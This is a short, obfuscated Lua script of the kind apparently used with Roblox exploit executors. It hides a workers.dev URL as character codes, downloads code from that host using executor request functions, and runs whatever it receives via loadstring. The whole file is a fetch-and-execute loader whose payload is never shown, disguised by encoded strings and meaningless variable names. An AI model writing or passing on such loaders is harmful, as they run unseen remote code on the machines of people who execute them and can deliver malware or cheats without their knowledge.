local _0x11EF: string =string.char(104,116,116,112,115,58,47,47,104,117,98,107,101,121,46,122,101,114,111,115,110,111,119,46,119,111,114,107,101,114,115,46,100,101,118,47)local function _0x6AF4(url: string): string?
local _0x55B6, _0xEAEF = pcall(function()
return game:HttpGet(url, true)
end)
if _0x55B6 and type(_0xEAEF) ==string.char(115,116,114,105,110,103)and #_0xEAEF > 0 then
return _0xEAEF
end
local _0xE18D = request or http_request or (syn and syn.request) or (http and http.request)
if _0xE18D then
local _0xADA1 = _0xE18D({
Url = url,
Method =string.char(71,69,84)})
if _0xADA1 and _0xADA1.StatusCode == 200 and type(_0xADA1.Body) ==string.char(115,116,114,105,110,103)then
return _0xADA1.Body
elseif _0xADA1 then
warn(string.format(string.char(70,97,105,108,101,100), _0xADA1.StatusCode, tostring(_0xADA1.Body)))
return nil
end
end
warn(string.char(70,97,105,108,101,100))
return nil
end
local _0x43B2 = _0x6AF4(_0x11EF)
if _0x43B2 then
local _0x6947, _0xE88A = loadstring(_0x43B2)
if _0x6947 then
task.spawn(_0x6947)
else
warn(string.char(70,97,105,108,101,100), _0xE88A)
end
end
